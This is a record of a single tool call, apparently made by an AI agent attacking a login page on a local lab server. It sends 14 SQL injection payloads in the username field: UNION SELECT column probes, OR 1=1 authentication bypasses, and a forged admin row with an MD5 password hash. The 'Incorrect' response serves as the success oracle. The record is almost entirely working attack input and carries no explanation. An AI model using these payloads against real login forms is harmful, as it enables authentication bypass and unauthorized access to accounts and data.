# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 UNION 构造登录行, 以是否仍回显 Incorrect 作为唯一可观测的注入 oracle","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"x","username":"{{params::row(u)}}"},"fuzztag":true,"keyword":"Incorrect","max-body-size":60,"max-requests":14,"method":"POST","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:33085/login.php","variables":{"u":["' UNION SELECT 1-- -","' UNION SELECT 1,2-- -","' UNION SELECT 1,2,3-- -","' UNION SELECT 1,2,3,4-- -","' UNION SELECT 1,'admin','x'-- -","' UNION SELECT 1,'admin','9dd4e461268c8034f5c8564e155c67a6'-- -","' OR 1=1-- -","' OR 1=1 LIMIT 1-- -","' UNION SELECT 1,'admin','x'#","admin' UNION SELECT 1,'admin','x'-- -","' UNION SELECT 1,'x','x'-- -","' UNION SELECT 1,2,3-- ","' UNION ALL SELECT 1,2,3-- -","' OR 'a'='a'-- -"]}},"identifier":"login_union_success_oracle"}
```

